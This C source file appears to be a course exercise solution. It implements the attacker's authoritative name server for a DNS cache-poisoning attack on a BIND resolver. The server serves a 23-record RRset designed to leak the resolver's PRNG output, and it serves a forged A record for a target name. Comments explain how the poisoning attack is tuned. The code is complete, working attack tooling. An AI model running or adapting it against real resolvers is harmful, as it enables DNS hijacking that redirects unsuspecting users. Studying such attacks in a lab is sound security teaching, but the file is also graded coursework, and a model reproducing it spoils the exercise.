/*
 * attacker_server.c — authoritative name server for the Ex2 RRset attack.
 *
 * Role (exercise doc p.10):
 *   - Serves the 23-record leak RRset used to recover PRNG outputs (packet #1).
 *   - Serves the forged A record (192.168.1.66) for the target name (packet #2,
 *     when the resolver follows the spoofed referral), and also on the
 *     post-attack verification query.
 *   - Behaves like a well-behaved authoritative server for everything else
 *     that may arrive (self NS/glue probes, NODATA, NXDOMAIN) so the
 *     resolver is never left waiting on us.
 *
 * Protocol guarantees:
 *   - RD (flags byte 2, LSB) is echoed from the query, as the exercise's
 *     DNS-flag notes require; byte 3's MSB (RA) is never tested.
 *   - The glue A record's compression pointer targets the first byte of
 *     the NS RDATA name (after RDLENGTH), not the RDLENGTH field itself.
 *   - Negative responses carry an SOA whose owner is the zone apex,
 *     not the queried name.
 *   - NODATA responses include the zone SOA with record TTL 0 (RFC 2308 §3).
 *
 * Compile (inside the attacker-ns container):
 *   gcc -Wall -Wextra -Werror -Wconversion attacker_server.c \
 *       -lnet -lpcap -o attacker_server
 *
 * Run with no arguments. Prints nothing, ever. Runs until killed.
 *
 * NOTE: -lnet/-lpcap are linked because that is the mandatory compile
 * command; this file intentionally does not use them (all traffic here is
 * honest, so a plain UDP socket suffices and the kernel computes checksums).
 */

#include <arpa/inet.h>
#include <netinet/in.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <unistd.h>

typedef uint8_t  u8;
typedef uint16_t u16;
typedef uint32_t u32;

/* ------------------------------------------------------------------ */
/* Constants                                                          */
/* ------------------------------------------------------------------ */

#define DNS_PORT        53u          /* authoritative server port        */
#define DNS_HDR_LEN     12u          /* DNS header size                  */
#define DNS_PTR_OFF     12u          /* question starts at offset 12     */

#define QTYPE_A         1u           /* host address                     */
#define QTYPE_NS        2u           /* name server                      */
#define QTYPE_SOA       6u           /* start of authority               */
#define QTYPE_ANY       255u         /* wildcard type                    */
#define CLASS_IN        1u           /* Internet class                   */

#define RCODE_NOERROR   0u
#define RCODE_NXDOMAIN  3u

#define DNS_FLAG_QR     0x8000u      /* response bit                     */
#define DNS_FLAG_AA     0x0400u      /* authoritative answer             */
#define DNS_FLAG_RD     0x0100u      /* recursion desired (echoed)       */

/*
 * MUST MATCH attacker_client.c. 23 is the minimal N whose CRT product of
 * maximal prime powers (2^4*3^2*5*7*11*13*17*19*23) reaches >= 2^32, so
 * the full 32-bit shuffle output r is recoverable from one response.
 */
#define RRSET_N         23u

/*
 * Leak RRset address pattern. MUST MATCH attacker_client.c: the client
 * reconstructs the canonical sorted order from this exact pattern. All
 * 23 records share the first three octets and differ only in the last,
 * therefore BIND's bytewise-lexicographic (network order) sort equals
 * ascending k and the canonical order is trivially known to both sides.
 * 10.77.0.0/24 is deliberately outside the lab's 192.168.1.0/24.
 */
#define RRSET_IP_B0     10u
#define RRSET_IP_B1     77u
#define RRSET_IP_B2     0u

/* Poisoned answer the resolver must cache for the target name. */
static const u8 POISON_IP[4] = { 192u, 168u, 1u, 66u };
/* This server's own address, used for self A answers and glue. */
static const u8 SELF_IP[4]   = { 192u, 168u, 1u, 201u };

/* High TTL per the forum recommendation ("some high value"): one week. */
#define RR_TTL          604800u

/*
 * Fixed names (safe to hardcode: they are not the attack target, which
 * comes from the environment). The leak name MUST MATCH attacker_client.c.
 */
static const char LEAK_NAME[]      = "leak.attacker.cybercourse.example.com";
static const char ATTACKER_ZONE[]  = "attacker.cybercourse.example.com";
static const char SELF_NS_NAME[]   = "ns.attacker.cybercourse.example.com";
static const char ROOT_SUFFIX[]    = "cybercourse.example.com";

/*
 * SOA fields for negative responses. The MINIMUM field participates in
 * negative caching (RFC 2308): 300 s comfortably covers the attack window
 * while keeping the warmup's negative entries alive throughout it.
 */
#define SOA_SERIAL      2u
#define SOA_REFRESH     3600u
#define SOA_RETRY       600u
#define SOA_EXPIRE      604800u
#define SOA_MINIMUM     300u

#define MAX_NAME_WIRE   255u         /* DNS limit on a domain name       */

/* ------------------------------------------------------------------ */
/* Byte helpers (all arithmetic explicit to satisfy -Wconversion)      */
/* ------------------------------------------------------------------ */

static u16 rd_u16(const u8 *p)
{
    return (u16)(((u16)p[0] << 8) | (u16)p[1]);
}

static void put_u16(u8 *p, u16 v)
{
    p[0] = (u8)(v >> 8);
    p[1] = (u8)(v & 0xFFu);
}

static void put_u32(u8 *p, u32 v)
{
    p[0] = (u8)(v >> 24);
    p[1] = (u8)((v >> 16) & 0xFFu);
    p[2] = (u8)((v >> 8) & 0xFFu);
    p[3] = (u8)(v & 0xFFu);
}

/* Compression pointer to an absolute offset within the message. */
static u16 dns_ptr(size_t off)
{
    return (u16)(0xC000u | (u16)off);
}

static char ascii_lower(char c)
{
    if (c >= 'A' && c <= 'Z') {
        return (char)(c + 32); /* 'a' - 'A' == 32 */
    }
    return c;
}

/* Case-insensitive equality for dotted names (both sides ASCII). */
static int ci_eq(const char *a, const char *b)
{
    while (*a != '\0' && *b != '\0') {
        if (ascii_lower(*a) != ascii_lower(*b)) {
            return 0;
        }
        a++;
        b++;
    }
    return (*a == '\0') && (*b == '\0');
}

/* Wire length of an uncompressed dotted name: strlen + 2. */
static size_t name_wire_len(const char *s)
{
    return strlen(s) + 2u;
}

/* Encode a dotted name as DNS labels. Returns the new offset. */
static size_t encode_name(u8 *buf, size_t off, const char *s)
{
    while (*s != '\0') {
        const char *dot = strchr(s, '.');
        size_t lab = (dot != NULL) ? (size_t)(dot - s) : strlen(s);
        buf[off] = (u8)lab;
        off++;
        memcpy(buf + off, s, lab);
        off += lab;
        s += lab;
        if (*s == '.') {
            s++;
        }
    }
    buf[off] = 0u; /* root label */
    return off + 1u;
}

/* ------------------------------------------------------------------ */
/* Query parsing                                                      */
/* ------------------------------------------------------------------ */

/*
 * Parse the single question of a well-formed standard query.
 * Assumption (documented): the QNAME in the question section is never
 * compressed, so a plain label walk is sufficient. Returns 0 on success,
 * -1 on anything unexpected (caller drops the packet silently).
 *
 * Outputs: dotted lowercased qname, QTYPE, and qend = offset just past
 * the question section (used to echo the question verbatim).
 */
static int parse_query(const u8 *msg, size_t n, char *qname,
                       size_t qcap, u16 *qtype, size_t *qend)
{
    size_t off = DNS_HDR_LEN;
    size_t used = 0;

    for (;;) {
        u8 lab;
        size_t i;

        if (off >= n) {
            return -1;
        }
        lab = msg[off];
        if (lab == 0u) {
            off++;
            break;
        }
        /* A query's QNAME must not contain compression pointers. */
        if ((lab & 0xC0u) != 0u) {
            return -1;
        }
        if (off + 1u + (size_t)lab > n) {
            return -1;
        }
        if (used + (size_t)lab + 1u >= qcap) {
            return -1;
        }
        for (i = 0u; i < (size_t)lab; i++) {
            qname[used] = ascii_lower((char)msg[off + 1u + i]);
            used++;
        }
        qname[used] = '.';
        used++;
        off += 1u + (size_t)lab;
    }

    if (used == 0u) {
        return -1; /* empty QNAME is not a query we care about */
    }
    if (off + 4u > n) {
        return -1;
    }

    qname[used - 1u] = '\0'; /* strip the trailing dot */
    *qtype = rd_u16(msg + off);
    if (rd_u16(msg + off + 2u) != CLASS_IN) {
        return -1; /* tolerate only IN class; drop the rest */
    }
    *qend = off + 4u;
    return 0;
}

/* ------------------------------------------------------------------ */
/* Response construction                                              */
/* ------------------------------------------------------------------ */

/*
 * Write the 12-byte header: original ID, QR|AA|echoed RD|rcode,
 * QDCOUNT=1, and the supplied answer/authority/additional counts.
 *
 * RD lives in header byte 2, LSB. The flags layout is QR|Opcode|AA|TC
 * in byte 2 and RD|RA|Z|Rcode in byte 3, so we test q[2] & 0x01 — byte
 * 3's MSB is RA, which is 0 in a query and must not gate the RD echo.
 */
static size_t build_header(u8 *r, const u8 *q, u16 rcode,
                           u16 an, u16 ns, u16 ar)
{
    u16 flags;

    r[0] = q[0]; /* ID echoed verbatim */
    r[1] = q[1];
    flags = DNS_FLAG_QR | DNS_FLAG_AA | rcode;
    if ((q[2] & 0x01u) != 0u) {
        flags |= DNS_FLAG_RD;
    }
    put_u16(r + 2, flags);
    put_u16(r + 4, 1u);  /* QDCOUNT */
    put_u16(r + 6, an);
    put_u16(r + 8, ns);
    put_u16(r + 10, ar);
    return DNS_HDR_LEN;
}

/* Echo the question section verbatim from the request. */
static size_t put_question(u8 *r, size_t off, const u8 *q, size_t qend)
{
    memcpy(r + off, q + DNS_PTR_OFF, qend - DNS_PTR_OFF);
    return off + (qend - DNS_PTR_OFF);
}

/*
 * RR preamble: owner compressed to a pointer at owner_off, then
 * <type><class><ttl>. Caller writes RDLENGTH and RDATA afterwards
 * (RDLENGTH depends on the record type).
 */
static size_t put_rr_hdr(u8 *r, size_t off, size_t owner_off,
                         u16 type, u32 ttl)
{
    put_u16(r + off, dns_ptr(owner_off));
    off += 2u;
    put_u16(r + off, type);
    off += 2u;
    put_u16(r + off, CLASS_IN);
    off += 2u;
    put_u32(r + off, ttl);
    off += 4u;
    return off;
}

/* Append a full A record (rdata = 4-byte IPv4 address). */
static size_t put_rr_a(u8 *r, size_t off, size_t owner_off,
                       const u8 ip[4], u32 ttl)
{
    off = put_rr_hdr(r, off, owner_off, QTYPE_A, ttl);
    put_u16(r + off, 4u); /* RDLENGTH */
    off += 2u;
    r[off]      = ip[0];
    r[off + 1u] = ip[1];
    r[off + 2u] = ip[2];
    r[off + 3u] = ip[3];
    return off + 4u;
}

/*
 * Append a full SOA record with the owner encoded INLINE (uncompressed).
 * The zone-apex owner is a fixed string, so inlining costs ~35 bytes and
 * avoids depending on any prior occurrence of the zone name in the
 * message. RNAME reuses the MNAME. rdlen = MNAME wire + RNAME wire +
 * five 32-bit fields.
 */
static size_t put_rr_soa(u8 *r, size_t off, const char *owner,
                         const char *mname, const char *rname, u32 ttl)
{
    size_t rdlen = name_wire_len(mname) + name_wire_len(rname) + 20u;

    off = encode_name(r, off, owner);
    put_u16(r + off, QTYPE_SOA);
    off += 2u;
    put_u16(r + off, CLASS_IN);
    off += 2u;
    put_u32(r + off, ttl);
    off += 4u;
    put_u16(r + off, (u16)rdlen);
    off += 2u;
    off = encode_name(r, off, mname);
    off = encode_name(r, off, rname);
    put_u32(r + off, SOA_SERIAL);  off += 4u;
    put_u32(r + off, SOA_REFRESH); off += 4u;
    put_u32(r + off, SOA_RETRY);   off += 4u;
    put_u32(r + off, SOA_EXPIRE);  off += 4u;
    put_u32(r + off, SOA_MINIMUM); off += 4u;
    return off;
}

/*
 * NODATA: NOERROR with an empty answer section and the zone SOA in the
 * authority section, with record TTL 0 per RFC 2308 §3. BIND's negative
 * TTL is min(SOA record TTL, SOA MINIMUM), so this yields a 0-second
 * negative TTL. This path never fires during the attack (only non-A
 * queries for the leak name reach it).
 */
static size_t build_nodata(u8 *r, const u8 *q, size_t qend)
{
    size_t off = build_header(r, q, RCODE_NOERROR, 0u, 1u, 0u);

    off = put_question(r, off, q, qend);
    return put_rr_soa(r, off, ATTACKER_ZONE, SELF_NS_NAME,
                      SELF_NS_NAME, 0u);
}

/*
 * NXDOMAIN: RCODE 3 with the zone's SOA in the authority section. The
 * SOA OWNER is the zone apex (RFC 1034/2308: the SOA in a negative
 * answer describes the authoritative zone, not the queried name),
 * encoded inline at the authority-section position.
 */
static size_t build_nxdomain(u8 *r, const u8 *q, size_t qend)
{
    size_t off = build_header(r, q, RCODE_NXDOMAIN, 0u, 1u, 0u);

    off = put_question(r, off, q, qend);
    return put_rr_soa(r, off, ATTACKER_ZONE, SELF_NS_NAME,
                      SELF_NS_NAME, RR_TTL);
}

/*
 * The 23-record leak RRset. Owners are compressed to a pointer at the
 * question, keeping the response well below the 512-byte no-fragmentation
 * bound agreed in the forum.
 */
static size_t build_rrset_answer(u8 *r, const u8 *q, size_t qend)
{
    size_t off = build_header(r, q, RCODE_NOERROR, RRSET_N, 0u, 0u);
    u32 k;

    off = put_question(r, off, q, qend);
    for (k = 1u; k <= (u32)RRSET_N; k++) {
        const u8 ip[4] = { RRSET_IP_B0, RRSET_IP_B1, RRSET_IP_B2, (u8)k };
        off = put_rr_a(r, off, DNS_PTR_OFF, ip, RR_TTL);
    }
    return off;
}

/* Forged A record for the target name (the poisoning cash-in). */
static size_t build_forged_a(u8 *r, const u8 *q, size_t qend)
{
    size_t off = build_header(r, q, RCODE_NOERROR, 1u, 0u, 0u);

    off = put_question(r, off, q, qend);
    return put_rr_a(r, off, DNS_PTR_OFF, POISON_IP, RR_TTL);
}

/* Direct A answer for our own nameserver name. */
static size_t build_self_a(u8 *r, const u8 *q, size_t qend)
{
    size_t off = build_header(r, q, RCODE_NOERROR, 1u, 0u, 0u);

    off = put_question(r, off, q, qend);
    return put_rr_a(r, off, DNS_PTR_OFF, SELF_IP, RR_TTL);
}

/*
 * NS answer for the self NS name / attacker zone, with a glue A in the
 * additional section. The glue owner reuses the NS rdata name via a
 * compression pointer.
 *
 * Compression-pointer subtlety: the pointer must reference the first
 * byte of the encoded NS name — the offset recorded after RDLENGTH is
 * written, not RDLENGTH itself. A pointer landing on RDLENGTH makes
 * BIND read the length bytes as label bytes and reject the record.
 */
static size_t build_self_ns_glue(u8 *r, const u8 *q, size_t qend)
{
    size_t off = build_header(r, q, RCODE_NOERROR, 1u, 0u, 1u);
    size_t rdata_name_off;

    off = put_question(r, off, q, qend);
    off = put_rr_hdr(r, off, DNS_PTR_OFF, QTYPE_NS, RR_TTL);
    put_u16(r + off, (u16)name_wire_len(SELF_NS_NAME));
    off += 2u;
    rdata_name_off = off; /* first byte of the NS RDATA name */
    off = encode_name(r, off, SELF_NS_NAME);
    /* Glue A for the NS name, pointing INTO the NS rdata name. */
    off = put_rr_hdr(r, off, rdata_name_off, QTYPE_A, RR_TTL);
    put_u16(r + off, 4u);
    off += 2u;
    r[off]      = SELF_IP[0];
    r[off + 1u] = SELF_IP[1];
    r[off + 2u] = SELF_IP[2];
    r[off + 3u] = SELF_IP[3];
    return off + 4u;
}

/* ------------------------------------------------------------------ */
/* Classification and dispatch                                        */
/* ------------------------------------------------------------------ */

/*
 * Classify one query and emit the response.
 *   leak name,  A            -> 23-RR leak RRset        (attack packet #1)
 *   leak name,  other        -> NODATA (+ SOA)
 *   target name, ANY type    -> forged A 192.168.1.66   (attack packet #2,
 *                               plus post-attack verification queries)
 *   self NS name, A          -> A 192.168.1.201
 *   self NS name, NS/ANY     -> NS + glue A
 *   attacker zone, NS/ANY    -> NS + glue A
 *   attacker zone, other     -> NODATA (+ SOA)
 *   anything else            -> NXDOMAIN + zone-apex SOA
 * The catch-all rows exist so a well-formed query is never left
 * unanswered: silence makes the resolver retransmit and stall the
 * attack window.
 */
static size_t classify_and_build(u8 *r, const char *qname, u16 qtype,
                                 const u8 *q, size_t qend,
                                 const char *target_name)
{
    if (ci_eq(qname, LEAK_NAME)) {
        if (qtype == QTYPE_A) {
            return build_rrset_answer(r, q, qend);
        }
        return build_nodata(r, q, qend);
    }
    if (ci_eq(qname, target_name)) {
        /* Answer for ANY qtype: the trigger uses an unassigned QTYPE,
         * the post-referral lookup uses A, and either way the resolver
         * must reach the forged record. */
        return build_forged_a(r, q, qend);
    }
    if (ci_eq(qname, SELF_NS_NAME)) {
        if (qtype == QTYPE_A) {
            return build_self_a(r, q, qend);
        }
        if (qtype == QTYPE_NS || qtype == QTYPE_ANY) {
            return build_self_ns_glue(r, q, qend);
        }
        return build_nodata(r, q, qend);
    }
    if (ci_eq(qname, ATTACKER_ZONE)) {
        if (qtype == QTYPE_NS || qtype == QTYPE_ANY) {
            return build_self_ns_glue(r, q, qend);
        }
        return build_nodata(r, q, qend);
    }
    return build_nxdomain(r, q, qend);
}

/* ------------------------------------------------------------------ */
/* main                                                               */
/* ------------------------------------------------------------------ */

int main(void)
{
    const char *tz;
    const char *tl;
    char target_name[256];
    size_t tz_len;
    size_t tl_len;
    int sock;
    struct sockaddr_in addr;
    u8 msg[2048];
    u8 resp[1600];

    /*
     * Attack target from the environment (never hardcoded; automated
     * tests inject different values). Per the forum these are guaranteed
     * to be defined and sane, but validate anyway and exit silently
     * rather than misbehave.
     */
    tz = getenv("TARGET_ZONE");
    tl = getenv("TARGET_LABEL");
    if (tz == NULL || tl == NULL) {
        return EXIT_FAILURE;
    }
    tz_len = strlen(tz);
    tl_len = strlen(tl);
    if (tz_len == 0u || tl_len == 0u ||
        tz_len > 63u || tl_len > 63u ||
        strchr(tz, '.') != NULL || strchr(tl, '.') != NULL) {
        return EXIT_FAILURE;
    }

    /* target_name = "<label>.<zone>.cybercourse.example.com"
     * Max: 63 + 1 + 63 + 1 + 23 + 1 = 152 < 256. */
    memcpy(target_name, tl, tl_len);
    target_name[tl_len] = '.';
    memcpy(target_name + tl_len + 1u, tz, tz_len);
    target_name[tl_len + 1u + tz_len] = '.';
    memcpy(target_name + tl_len + 2u + tz_len, ROOT_SUFFIX,
           sizeof(ROOT_SUFFIX)); /* includes the terminating NUL */

    sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (sock < 0) {
        return EXIT_FAILURE;
    }
    if (setsockopt(sock, SOL_SOCKET, SO_REUSEADDR,
                   &(int){ 1 }, sizeof(int)) != 0) {
        close(sock);
        return EXIT_FAILURE;
    }

    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_ANY);
    addr.sin_port = htons((uint16_t)DNS_PORT);
    if (bind(sock, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        close(sock);
        return EXIT_FAILURE;
    }

    for (;;) {
        struct sockaddr_in cli;
        socklen_t clen = sizeof(cli);
        ssize_t n = recvfrom(sock, msg, sizeof(msg), 0,
                             (struct sockaddr *)&cli, &clen);
        const u8 *q;
        char qname[MAX_NAME_WIRE + 1u];
        u16 qtype;
        size_t qend;
        size_t rlen;

        if (n < (ssize_t)DNS_HDR_LEN) {
            continue; /* runt or error: drop silently */
        }
        q = (const u8 *)msg;

        /* Standard query only: QR clear, opcode 0, exactly one question. */
        if ((q[2] & 0x80u) != 0u || (q[2] >> 3) != 0u ||
            rd_u16(q + 4) != 1u) {
            continue;
        }
        if (parse_query(q, (size_t)n, qname, sizeof(qname),
                        &qtype, &qend) != 0) {
            continue;
        }

        rlen = classify_and_build(resp, qname, qtype, q, qend, target_name);
        (void)sendto(sock, resp, rlen, 0,
                     (struct sockaddr *)&cli, clen);
    }
}